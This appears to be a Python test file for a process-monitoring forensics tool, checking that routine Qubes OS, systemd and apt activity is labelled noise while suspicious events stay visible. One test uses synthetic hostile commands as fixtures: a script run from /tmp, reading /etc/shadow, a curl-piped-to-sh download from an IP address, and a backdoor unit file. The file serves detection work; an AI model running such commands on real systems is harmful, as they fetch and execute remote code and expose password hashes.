"""Tuning round 14 (0.17.0): a 41-hour Qubes case with a reboot in the middle. Synthetic events shaped like it."""
from test_tuning import SHELL, TuningCase
from noxy import analysis, util

FORK = 1600                                        # qrexec-fork-server: dom0 calls go through it


class QrexecServiceTests(TuningCase):
    def test_app_icon_requests_are_plumbing(self):
        """dom0 asks for app icons (qubes.GetImageRGBA) all day: the service, its wrapper and the icon conversion."""
        ev = self.ev
        ev.run(FORK, 1, "/usr/bin/qrexec-fork-server", "/usr/bin/qrexec-fork-server")
        ev.run(1701, FORK, "/usr/bin/systemctl", "systemctl is-active --quiet qubes-qrexec-agent")
        ev.run(1702, FORK, "/usr/bin/logger", "logger -t qubes.GetImageRGBA+-dom0")
        ev.run(1703, FORK, "/usr/bin/dash", "/bin/sh /etc/qubes-rpc/qubes.GetImageRGBA")
        ev.run(1704, 1703, "/usr/bin/mktemp", "mktemp /tmp/qimg-XXXXXXXX.png")
        ev.run(1705, 1703, "/usr/bin/rsvg-convert", "rsvg-convert -w 128 -h 128 -o /tmp/qimg-Bkx3SckH.png /usr/share/icons/hicolor/scalable/apps/org.xfce.thunar.svg")
        ev.run(1706, 1704 + 10, "/usr/bin/gm", 'gm identify -format "%w %h %m" /usr/share/icons/hicolor/scalable/apps/org.xfce.thunar.svg')
        ev.run(1707, 1703, "/usr/bin/rm", "rm -f /tmp/qimg-Bkx3SckH.png")
        x, procs, _ = self.analyse()
        for pid in (FORK, 1701, 1702, 1703, 1704, 1705, 1706, 1707):
            self.assertEqual(procs[pid][0]["noise"], "qubes", pid)
        self.assertFalse(x["findings"])

    def test_your_terminal_is_not_plumbing(self):
        """dom0 starts your terminal through qrexec too: what you run in it stays visible."""
        ev = self.ev
        ev.run(FORK, 1, "/usr/bin/qrexec-fork-server", "/usr/bin/qrexec-fork-server")
        ev.run(1801, FORK, "/usr/bin/xfce4-terminal", "xfce4-terminal")
        ev.run(1802, 1801, "/usr/bin/bash", "bash", tty="pts1")
        ev.run(1803, 1802, "/usr/bin/ls", "ls --color=auto -la", tty="pts1", pcmd="bash")
        ev.run(1804, 1802, "/usr/bin/podman", "podman run --rm -it -u 0 docker.io/remnux/remnux-distro bash", tty="pts1", pcmd="bash")
        ev.run(1805, 1802, "/usr/bin/dash", "/bin/sh -- /usr/bin/qvm-open-in-dvm https://example.org", tty="pts1", pcmd="bash")
        ev.run(1806, 1805, "/usr/bin/expr", 'expr @https://example.org : "@[A-Za-z][A-Za-z0-9+]*://"', tty="pts1")
        x, procs, _ = self.analyse()
        for pid in (1801, 1802, 1803, 1804, 1805):
            self.assertIsNone(procs[pid][0]["noise"], pid)
        self.assertEqual(procs[1806][0]["noise"], "qubes", "qvm-open-in-dvm's own URL check")

    def test_gui_agent_starting_the_session(self):
        ev = self.ev
        ev.run(900, 1, "/usr/bin/qubes-gui-runuser", "/usr/bin/qubes-gui-runuser user /bin/sh -l -c exec /usr/bin/xinit")
        ev.run(901, 900, "/usr/bin/xinit", "/usr/bin/xinit /etc/X11/Xsession qubes-session -- /usr/lib/qubes/qubes-xorg-wrapper :0")
        ev.run(902, 901, "/usr/lib/xorg/Xorg", "/usr/lib/xorg/Xorg :0 -nolisten tcp vt07 -wr -config xorg-qubes.conf")
        ev.run(903, 902, "/usr/bin/xkbcomp", '/usr/bin/xkbcomp -w 1 -R/usr/share/X11/xkb -xkm - -em1 "x"')
        x, procs, _ = self.analyse()
        for pid in (900, 901, 902, 903):
            self.assertEqual(procs[pid][0]["noise"], "qubes", pid)


class SystemAndPackageTests(TuningCase):
    def test_boot_and_timer_units(self):
        ev = self.ev
        ev.run(500, 1, "/usr/lib/systemd/systemd-executor", "/usr/lib/systemd/systemd-executor --deserialize 96", uid=0)
        ev.run(501, 500, "/usr/sbin/logrotate", "/usr/sbin/logrotate /etc/logrotate.conf", uid=0)
        ev.run(502, 501, "/usr/bin/dash", 'sh -c "/usr/lib/rsyslog/rsyslog-rotate"', uid=0)
        ev.run(503, 502, "/usr/bin/systemctl", "systemctl kill -s HUP --kill-whom=main rsyslog.service", uid=0)
        ev.run(504, 500, "/usr/sbin/modprobe", "modprobe xenfs", uid=0)
        x, procs, _ = self.analyse()
        for pid in (501, 502, 503, 504):
            self.assertEqual(procs[pid][0]["noise"], "system", pid)

    def test_a_unit_running_something_from_tmp_stays(self):
        ev = self.ev
        ev.run(600, 1, "/usr/lib/systemd/systemd-executor", "/usr/lib/systemd/systemd-executor --deserialize 3", uid=0)
        ev.run(601, 600, "/usr/bin/bash", "/bin/bash /tmp/.x/update.sh", uid=0)
        ev.run(602, 601, "/usr/bin/cat", "cat /etc/shadow", uid=0)
        ev.run(603, 600, "/usr/bin/bash", 'bash -c "curl -s http://198.51.100.7/a | sh"', uid=0)
        x, procs, _ = self.analyse()
        for pid in (601, 602, 603):
            self.assertIsNone(procs[pid][0]["noise"], pid)
        self.assertTrue(any(f["sev"] == "high" for f in x["findings"]), "the download into a shell is still a finding")

    def test_what_apt_and_dpkg_run(self):
        ev = self.ev
        ev.run(700, SHELL, "/usr/bin/sudo", "sudo apt-get install qubes-video-companion", tty="pts1", pcmd="bash")
        ev.run(701, 700, "/usr/bin/apt-get", "apt-get install qubes-video-companion", uid=0)
        ev.run(702, 701, "/usr/bin/dpkg", "/usr/bin/dpkg --unpack x.deb", uid=0)
        ev.run(703, 702, "/usr/bin/dash", "/bin/sh /var/lib/dpkg/info/mailcap.postinst triggered", uid=0)
        ev.run(704, 701, "/usr/bin/perl", "/usr/bin/perl /usr/sbin/dpkg-preconfigure --apt", uid=0)
        x, procs, _ = self.analyse()
        self.assertIsNone(procs[700][0]["noise"], "the command you typed stays")
        self.assertIn(procs[702][0]["noise"], ("desktop", "packages"), "dpkg itself was already background")
        for pid in (703, 704):
            self.assertEqual(procs[pid][0]["noise"], "packages", pid)
        self.assertFalse([f for f in x["findings"] if "perl" in f["what"]], "no 'perl executed' for apt's own scripts")

    def test_sysmon_rewriting_its_unit(self):
        ev = self.ev
        ev._add(key="persist", syscall="openat", pid=870, ppid=1, exe="/usr/bin/sysmon", uid=0)
        self.con.execute("UPDATE events SET paths=? WHERE pid=870", ('["/etc/systemd/system/sysmon.service"]',))
        ev._add(key="persist", syscall="openat", pid=871, ppid=1, exe="/usr/bin/sysmon", uid=0)
        self.con.execute("UPDATE events SET paths=? WHERE pid=871", ('["/etc/systemd/system/backdoor.service"]',))
        x, _, _ = self.analyse()
        w = {e["pid"]: e for e in x["watches"]}
        self.assertEqual(w[870]["noise"], "sysmon")
        self.assertIsNone(w[871]["noise"], "another unit file written by the same name stays a finding")


class ChainTests(TuningCase):
    def test_a_later_process_is_never_a_parent(self):
        """Your shell started before the case (not logged); its pid comes back after a reboot as an icon helper."""
        ev = self.ev
        t = self.t0
        ev.run(1925, 1491, "/usr/bin/mkdir", "mkdir -p /tmp/test-dropped-files", tty="pts1", ts=t + 10)
        ev.run(1491, 1481, "/usr/bin/gm", "gm convert -depth 8 -size 128x128 /tmp/qimg-oSDSowXZ.png rgba:-", ts=t + 3600)
        ev.run(1481, 1479, "/usr/bin/dash", "/bin/sh /etc/qubes-rpc/qubes.GetImageRGBA", ts=t + 3600)
        x, procs, _ = self.analyse()
        self.assertIsNone(procs[1925][0]["noise"], "linked to a process from the future")
        p = procs[1925][0]
        self.assertEqual(p["depth"], 0, "a root: its parent never showed up")

    def test_reused_pid_is_not_a_re_exec(self):
        ev = self.ev
        t = self.t0
        ev.run(4000, SHELL, "/usr/bin/bash", "bash script.sh", ts=t + 1)
        ev.run(4000, 1, "/usr/sbin/agetty", "/sbin/agetty - linux", ts=t + 7200, uid=0)
        x, procs, _ = self.analyse()
        later = procs[4000][-1]
        self.assertEqual(later["depth"], 0, "a new process with a reused pid hangs on its own parent, not on the old image")


class FileAndWireTests(TuningCase):
    def test_remnux_home_inside_the_container(self):
        ev = self.ev
        ev.file(2037, "/usr/bin/bash", "/root/.bash_history")
        ev.file(2443, "/usr/lib/jvm/java-21-openjdk-amd64/bin/java", "/root/.config/ghidra/ghidra_12.1.4_PUBLIC/preferences")
        ev.file(2523, "/usr/bin/touch", "/root/files/dropped/persisted.txt")
        self.con.commit()
        rows = {r["path"]: r for r in analysis.file_creations(self.con, self.sid)["rows"]}
        self.assertEqual(rows["/root/.bash_history"]["noise"], "containers")
        self.assertEqual(rows["/root/.config/ghidra/ghidra_12.1.4_PUBLIC/preferences"]["noise"], "containers")
        self.assertIsNone(rows["/root/files/dropped/persisted.txt"]["noise"], "the case folder stays visible")

    def test_connect_results_in_words(self):
        self.assertEqual(util.connect_result("no", "-115"), "in progress (non-blocking)")
        self.assertEqual(util.connect_result("no", "-111"), "refused")
        self.assertEqual(util.connect_result("yes", "0"), "connected")
        self.assertEqual(util.connect_result("no", "-7"), "failed (-7)")

    def test_relative_ssh_path_reads_as_access(self):
        sev, why = analysis.classify_watch({"key": "persist", "exe": "/usr/bin/ls", "paths": [".ssh"]})
        self.assertEqual(sev, "high")
        self.assertIn("SSH folder accessed by ls", why)

    def test_firefox_and_ublock_infrastructure_is_common(self):
        for host in ("mozilla-ohttp.fastly-edge.com", "prod.ohttp-gateway.prod.webservices.mozgcp.net", "deb.qubes-os.org",
                     "ublockorigin.github.io", "safebrowsing.googleapis.com"):
            self.assertTrue(analysis._benign(host), host)
        for host in ("evil.github.io", "kit.pages.dev", "cdn.jsdelivr.net", "storage.googleapis.com", "x.fastly-edge.com"):
            self.assertFalse(analysis._benign(host), host)
